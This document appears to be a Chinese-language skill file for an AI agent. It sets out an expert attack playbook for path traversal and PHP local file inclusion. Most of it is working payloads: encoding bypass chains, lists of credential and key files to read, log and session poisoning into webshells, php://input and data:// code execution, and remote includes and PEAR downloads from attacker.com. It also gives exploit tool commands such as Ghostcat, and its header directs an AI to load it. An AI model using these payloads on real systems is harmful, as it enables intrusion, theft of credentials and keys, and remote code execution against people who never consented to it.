---
name: path-traversal-lfi
description: >-
  路径遍历与 LFI——文件路径、下载端点、include、解压、wrapper 行为暴露文件系统控制时用。
category: web
layer: technique
tags: [technique, web, path, traversal, lfi]
---

# 技能：路径遍历 / 本地文件包含（LFI）——专家攻击剧本

> **AI 加载指令**：专家级路径遍历与 LFI。涵盖编码绕过序列、操作系统差异、过滤绕过、PHP wrapper 利用、日志投毒到 RCE，以及路径遍历（只读）与 LFI（执行）的关键区别。基础模型会遗漏编码链和 RCE 升级路径。

## 0. 相关路由与首轮链

- [upload insecure files](../upload-insecure-files/SKILL.md) 当主要攻击面是上传工作流而非包含/读取原语。
- [ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md) 当目标是 **Java 后端**（Spring、Jetty、Undertow、Vert.x）且标准 `../`/`%2e%2e`/`%252e` 被 WAF 阻断时——Ghost Bits 用 `阮`(U+962E) 替换 `.`、`阯`(U+962F) 替换 `/`，经 Spring CVE-2025-41242 和 Jetty `%2>` 十六进制折叠重启遍历。
- 完整探测清单、VCS 恢复工具与决策树见 [insecure-source-code-management](../insecure-source-code-management/SKILL.md)；仅搜集暴露路径先走 [recon-and-methodology](../recon-and-methodology/SKILL.md) §13。

首轮遍历链：
```
../etc/passwd
../../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
..\\..\\..\\windows\\win.ini
```
敏感路径（`.git/`、`.svn/`、`/.env`、备份）状态码判据：目录 `403` 不等于不存在（列表被拒时目录很可能仍存在，继续请求 `/.git/HEAD`）；目录 `403`+具体文件 `200` 是强信号；目录 `404` 通常路径不存在或边缘层阻断，换命名惯例/父路径，勿同路径反复换 payload。

## 1. 核心概念

**路径遍历**：通过 `../` 跳出预期目录读取任意文件（`index.php?page=../../../../etc/passwd` → `/etc/passwd`）。**LFI**：PHP 中用户输入控制 `include()`/`require()` 时文件作为 PHP 代码被**执行**（非仅读取）。

## 2. 遍历序列变体（过滤策略决定编码）

过滤策略决定用哪种编码：基础 → URL 编码（过滤器在解码前检查） → 双重 URL 编码（服务器解码一次、过滤器在解码前检查） → Unicode/超长 UTF-8 → 混合编码 → 剥离 `../` 的冗余序列 → 空字节截断。

```
基础:   ../../../etc/passwd ; ..\..\..\windows\system32\drivers\etc\hosts
URL:    %2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd (%2f='/') ; %2e%2e%5c%2e%2e%5c%2e%2e%5c (%5c='\')
双重URL: %252e%252e%252f%252e%252e%252f (%25='%') ; ..%252f..%252fetc%252fpasswd
超长UTF-8: ..%c0%af..%c0%af ('/' 超长) ; ..%c1%9c..%c1%9c ('\' 超长) ; ..%ef%bc%8f (全角'／')
混合:   ..%2F..%2Fetc%2Fpasswd ; ....//....//etc/passwd ; ..././
剥离绕过: ....// (剥离../后成../) ; ..././ (剥离./后成../)
空字节(PHP<5.3.4): ../../../../etc/passwd%00.jpg ; ../../../../etc/passwd%00.php
```
另：绝对路径 `/etc/passwd`（未加前缀时）；Windows UNC `\\127.0.0.1\C$\Windows\win.ini`。

## 3. 目标文件清单

**Linux**：`/etc/passwd`(用户) `/etc/shadow`(哈希,需root) `/etc/hosts`(横向) `/etc/hostname` `/proc/self/environ`(凭据/API密钥) `/proc/self/cmdline` `/proc/self/fd/0` `/proc/[pid]/maps` `/var/log/apache2/access.log` `/var/log/apache2/error.log` `/var/log/nginx/access.log` `/var/log/auth.log` `/var/mail/www-data` `/home/USER/.ssh/id_rsa` `/home/USER/.ssh/authorized_keys` `/home/USER/.bash_history` `/home/USER/.aws/credentials` `/tmp/sess_SESSIONID`(session.save_path=/tmp)。

**Web 配置**：`/var/www/html/.env` `/var/www/html/config.php` `/var/www/html/wp-config.php` `/etc/apache2/sites-enabled/` `/etc/nginx/sites-enabled/` `/usr/local/etc/nginx/nginx.conf`。

**Windows**：`C:\Windows\System32\drivers\etc\hosts` `C:\Windows\win.ini` `C:\Windows\System32\config\SAM`(NTLM) `C:\inetpub\wwwroot\web.config`(连接串) `C:\inetpub\wwwroot\global.asa` `C:\xampp\htdocs\wp-config.php` `C:\Users\Administrator\.ssh\id_rsa` `C:\ProgramData\MySQL\MySQL Server 8\my.ini`。

## 4. 过滤绕过检查清单

当 `../` 被剥离/阻断：
```
□ 尝试 URL 编码：%2e%2e%2f
□ 尝试双重 URL 编码：%252e%252e%252f
□ 尝试超长 UTF-8：..%c0%af / ..%ef%bc%8f
□ 尝试混合编码：..%2F 或 ..%5C（Linux 上的反斜杠）
□ 尝试冗余序列：....// 或 ..././（剥离一次 → 仍是 ../）
□ 尝试空字节：/../../../etc/passwd%00
□ 尝试绝对路径：/etc/passwd（若未添加路径前缀）
□ 尝试 Windows UNC（Windows 服务器）：\\127.0.0.1\C$\Windows\win.ini
```
高频参数名（频率高→低）：`filename`/`file`/`path`(极高,直接文件操作)、`page`/`include`/`template`(高,模板包含)、`url`/`src`/`href`(高,资源加载)、`download`/`read`/`load`(中)、`dir`/`folder`/`root`(中)、`hdfile`/`inputFile`/`XFileName`(低,CMS特有)、`FileUrl`/`filePath`/`docPath`(低,企业应用)。完整列表另含 `doc view load read lang site layout module folder root pg conf data content name readfile`。高频端点：`down.php`/`download.jsp`/`download.asp`/`readfile.php`/`file_download.php`/`getfile.php`/`view.php`/`export`/`report`/`template`/`preview`。绕过技术分布：绝对路径最常见、WEB-INF/web.xml(Java)常见、Base64 路径参数中等、双重 URL 编码中等、UTF-8 超长(`%c0%ae`)罕见但有效、空字节(`%00`)遗留(PHP<5.3.4)。

另需测试位置：HTTP 请求头、cookie、表单 `action` 值、导入/上传功能等所有可能把用户输入拼接进文件路径的地方。待测试参数：`?file= ?page= ?include= ?path= ?doc= ?view= ?load= ?read= ?template= ?lang= ?url= ?src= ?content= ?site= ?layout= ?module=`。

## 5. PHP LFI → RCE 升级路径

判据：路径遍历是**只读**任意文件读取；LFI 在 PHP `include()`/`require()` 控制下是**执行**。升级链：读 `/etc/passwd` 枚举用户 → 读 `/proc/self/environ` 找 API 密钥/数据库密码 → 读应用配置找凭据横向 → 读 SSH 私钥直接登录 → 找日志路径投毒 → LFI RCE。LFI 侧：日志投毒→webshell、会话文件投毒→webshell、`php://input`/`data://` 直接执行、`php://filter` 读源码发现更多漏洞。

**日志投毒**（最可靠）：
```
GET / HTTP/1.1
User-Agent: <?php system($_GET['cmd']); ?>
```
然后包含 `?page=../../../../var/log/apache2/access.log&cmd=id`。SSH 用户名注入：`ssh '<?php system($_GET["cmd"]); ?>'@target.com` → 包含 `/var/log/auth.log`。邮件日志：发主题含 PHP 的邮件（SMTP `DATA` + `Subject: <?php system($_GET['c']); ?>`）→ 包含 `/var/log/mail.log`。

**会话文件投毒**：在被存入会话的参数（如 `username`/`lang`）发送 PHP 代码 → 包含 `?page=../../../../tmp/sess_SESSIONID&cmd=id`（会话 ID 来自 cookie `PHPSESSID`；路径亦可为 `/var/lib/php/sessions/sess_SESSIONID`）。

**`/proc/self`**：`/proc/self/environ` 投毒（`User-Agent` 注入 PHP，需 CGI/FastCGI）→ 包含；`/proc/self/fd/0..255` 爆破（文件上传后临时 fd，在清理前包含）。需 PHP 路径长度截断时用 `.`/`/./` 填充 255+ 字符丢弃追加的 `.php`。

**phpinfo() 辅助**：向 phpinfo POST multipart 文件 → 响应读 `tmp_name`(`/tmp/phpXXXXXX`) → 清理前包含（竞态窗口约 10ms，需大量并发）。

| 方法 | 前置条件 | payload |
|---|---|---|
| 日志投毒（Apache） | LFI + access.log 可读 | UA 注入 `<?php system($_GET['c']);?>` → 包含 `/var/log/apache2/access.log` |
| 日志投毒（SSH） | LFI + auth.log 可读 | `<?php system('id');?>@target` 作 SSH 用户名 → 包含 `/var/log/auth.log` |
| 日志投毒（邮件） | LFI + 邮件日志可读 | 主题含 PHP → 包含 `/var/log/mail.log` |
| /proc/self/fd 爆破 | LFI + Linux | 爆破 `/proc/self/fd/0`..`/proc/self/fd/255` |
| /proc/self/environ | LFI + CGI/FastCGI | UA 注入 PHP → 包含 |
| iconv CVE-2024-2961 | glibc<2.39 + `php://filter` | `php://filter/convert.iconv.UTF-8.ISO-2022-CN-EXT/resource=` 堆溢出→RCE；工具 cnext-exploits / cfreal/cnext-exploits，无需可写路径或日志投毒 |
| phpinfo() 辅助 | LFI + phpinfo 可访问 | multipart 上传临时文件竞态包含 |
| PHP 会话 | LFI + 会话文件可写 | 注入会话 → 包含 `/tmp/sess_SESSIONID` 或 `/var/lib/php/sessions/sess_SESSIONID` |
| 上传竞态 | LFI + 上传端点 | 上传 PHP → 校验/删除前包含 |

具体请求骨架：
```
# /proc/self/environ 投毒（User-Agent 被反射到进程环境）
GET /vuln.php?page=/proc/self/environ
User-Agent: <?php system($_GET['c']); ?>

# 日志投毒（Apache 访问日志）
GET /<?php system($_GET['c']); ?> HTTP/1.1
# 然后包含：/var/log/apache2/access.log

# SSH 认证日志（用户名字段）
ssh '<?php system($_GET["c"]); ?>'@target
# 然后包含：/var/log/auth.log

# 邮件日志（SMTP 主题）
MAIL FROM:<attacker@evil.com>
RCPT TO:<victim@target.com>
DATA
Subject: <?php system($_GET['c']); ?>
.
# 然后包含：/var/log/mail.log

# PHP 会话文件投毒
GET /page.php?lang=<?php system($_GET['c']); ?>
# 会话文件：/tmp/sess_PHPSESSID 或 /var/lib/php/sessions/sess_PHPSESSID

# phpinfo() 辅助竞态：POST multipart → 暴露 tmp_name(/tmp/phpXXXXXX) → 清理前包含

# iconv CVE-2024-2961：PHP 过滤器链 glibc iconv 缓冲区溢出，无需可写路径或日志投毒
```

## 6. PHP wrapper 利用矩阵

**路径长度截断**：PHP 历史存在路径长度限制，用 `.` 或 `/./` 填充截断追加扩展名：`?page=../../../../etc/passwd/./././././././././././............`（255+ 字符），服务器追加 `.php` 时被丢弃。PHP<5.3.4 可用 `?page=../../../../etc/passwd%00`。

**`php://filter`**（最强，先试，不执行的文件读取）：
```
php://filter/convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=/etc/passwd
php://filter/read=string.rot13/resource=config.php
php://filter/convert.iconv.UTF-8.UTF-16LE/resource=config.php
php://filter/convert.iconv.UTF-8.UTF-16/resource=index.php
php://filter/zlib.deflate/resource=index.php
php://filter/convert.base64-encode|convert.base64-encode/resource=/etc/passwd
```
解码返回 base64 即得文件内容（含 PHP 源码）。

**过滤器链 RCE**（synacktiv/php_filter_chain_generator）：链接多个 `convert.iconv` 无需上传即可写任意字节；`python3 php_filter_chain_generator.py --chain '<?php system("id");?>'`（变体 `--chain '<?php system($_GET["c"]); ?>'`）→ 生成 `php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|...|/resource=php://temp`。**convert.iconv + dechunk oracle**（盲读）：synacktiv/php_filter_chains_oracle_exploit（filters_chain_oracle_exploit）按错误/行为差异逐字符读文件。**wrapwrap**（ambionics/wrapwrap）：过滤器链加任意前后缀 → 把文件读取转为 XXE/SSRF/反序列化触发器。

**`php://input`**（需 `allow_url_include=On`）：
```
POST vulnerable.php?page=php://input
Content-Type: application/x-www-form-urlencoded
Body: <?php system('id'); ?>
```
**`data://`**：
```
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=&cmd=id   (= <?php system($_GET['cmd']); ?>)
data://text/plain,<?php system('id');?>
data:text/plain,<?php system('id');?>    ← 无双斜杠变体同样有效
```
**RFI**（`allow_url_include=On`，少见）：`?page=http://attacker.com/shell.txt`、`?page=ftp://attacker.com/shell.php`（托管含 `<?php system($_GET['cmd']); ?>` 的 shell.txt）。
**`phar://`**：`phar://uploaded.phar/test.php`、`phar:///tmp/upload.phar/anything` → 触发元数据反序列化→POP 链→RCE（需上传精心构造的 phar，可伪装 JPEG 的 phar-jpg polyglot）。**`zip://`**：`zip://uploaded.zip%23shell.php`、`zip:///tmp/upload.zip#shell.php`（上传含 PHP 文件的 ZIP）。**`expect://`**：`expect://id`、`expect://ls`（需 expect 扩展，少见但值得检查）。

`data://` 中 base64 串 `PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=` = `<?php system($_GET['cmd']); ?>`；`data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==` = `<?php system('id'); ?>`。

## 7. PEARCMD LFI 到 RCE（Docker PHP 镜像常见；需 `register_argc_argv=On`）

| 方法 | payload |
|---|---|
| config-create | `/?file=pearcmd.php&+config-create+/<?=phpinfo()?>+/tmp/shell.php`；完整 `GET /index.php?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=phpinfo()?>+/tmp/shell.php` |
| man_dir | `/?file=pearcmd.php&+-c+/tmp/shell.php+-d+man_dir=<?=phpinfo()?>+-s+`；完整含 `+-d+man_dir=<?=system($_GET[0])?>` |
| download | `/?file=pearcmd.php&+download+http://attacker.com/shell.php` |
| install | `/?file=pearcmd.php&+install+http://attacker.com/shell.tgz`；变体 `/evil.tgz` |

## 8. 服务器 / 框架特有技术

### Windows FindFirstFile 通配符（仅 Windows）

NTFS 生成 8.3 短文件名（如 `LONGFI~1.TXT`）。`<` 匹配任意单字符、`>` 匹配任意序列（类似 `?`/`*` 但用于文件 API）：`php<<` 匹配 `php5`/`phtml` 等；`..\..\windows\win.ini` → 模糊匹配 `..\..\windows\win<<`；`include("php<<")`（匹配任意 `.php*` 文件）、`include("shel>")`（后面仅 1 字符时匹配 `shell.php`）。当确切文件名未知时很有用。

**Spring 资源加载**（用户输入流入 `ClassPathResource(userInput)` / `getResourceAsStream("/templates/"+userInput)` / `getResourceAsStream("/WEB-INF/"+userInput)`）：`GET /download?file=../WEB-INF/web.xml`、`../WEB-INF/classes/application.properties`、`../WEB-INF/classes/META-INF/persistence.xml`、`../WEB-INF/classes/application.yml`、`../WEB-INF/classes/bootstrap.properties`。高价值 Java 目标：`/WEB-INF/web.xml`(servlet 映射/过滤器链) `/WEB-INF/classes/application.properties`(凭据) `/WEB-INF/classes/application.yml` `/WEB-INF/lib/`(JAR 反编译) `/META-INF/MANIFEST.MF` `/META-INF/context.xml`。`ResourceHttpRequestHandler` 静态资源：`GET /static/..%252f..%252fWEB-INF/web.xml`、`GET /static/..;/..;/WEB-INF/web.xml`(Tomcat 路径参数规范化)。

**Tomcat 路径参数 `..;/`**：Tomcat 在路径解析前剥离 `;` 到下一个 `/`，上游代理/WAF 可能不：`GET /app/..;/manager/html`（解析为 `/manager/html`）、`GET /app/..;jsessionid=x/..;/WEB-INF/web.xml`。WAF 视 `/app/..;/manager/html` 为 `/app/` 下路径放行，Tomcat 规范化 `..;` 为 `..` 上跳。**AJP Ghostcat CVE-2020-1938**（端口 8009，9.0.31 前 `secretRequired` 未设）：
```
python3 ajpShooter.py http://target:8009 /WEB-INF/web.xml read
python3 ajpShooter.py http://target:8009 / eval --ajp-secret="" \
  -H "javax.servlet.include.request_uri:/anything" \
  -H "javax.servlet.include.servlet_path:/uploads/avatar.txt"
```
Tomcat 双重 URL 解码：`GET /%252e%252e/%252e%252e/etc/passwd`。

**Nginx alias 尾部斜杠陷阱**：`location /assets { alias /data/; }`（缺尾斜杠）→ `/assets../etc/passwd` 映射为 `/etc/passwd`；变体 `GET /assets..%2f..%2fetc%2fpasswd HTTP/1.1`。差一错误：`location /img { alias /var/images; }` → `/img../secret`→`/var/secret`。规则：`location` 前缀与 alias 路径必须同时以 `/` 结尾或同时不以 `/` 结尾。正确：`location /assets/ { alias /data/; }`。

**Node.js path 模块**：`path.join(__dirname,'uploads',req.params.name)` + `res.sendFile`；Express 在 `path.join` 前对 `req.params` URL 解码 → `GET /files/..%2f..%2f..%2fetc%2fpasswd` 得 `/etc/passwd`。`express.static()` 对路径 `decodeURIComponent`+`path.normalize()`，双重编码 `%252e%252e%252f` 在中间件解码一次+static 再解码时绕过（v14+ 拒 `%00`，旧版截断）。`url.parse()` 不解析遍历、`new URL()` 规范化路径，混用 `url.parse()`+`path.join()` 可允许本被规范的遍历。

**IIS 短文件名枚举（~1）**：NTFS 8.3 短名（如 `LONGFI~1.TXT`），IIS 对有效/无效短名前缀响应不同：
```
GET /W~1.ASP HTTP/1.1  -> 404 （名称模式有效）
GET /Z~1.ASP HTTP/1.1  -> 400 （错误请求）
步骤 1：/A~1* -> 404 = 存在 A 开头文件
步骤 2：/AB~1* -> 404 = 存在 AB 开头文件
步骤 3：/ABCDEF~1.A* -> 404 = 扩展名以 A 开头
java -jar iis_shortname_scanner.jar https://target.com/
```
影响：发现隐藏备份/配置/源码，缩小爆破空间，禁用目录列表也有效。
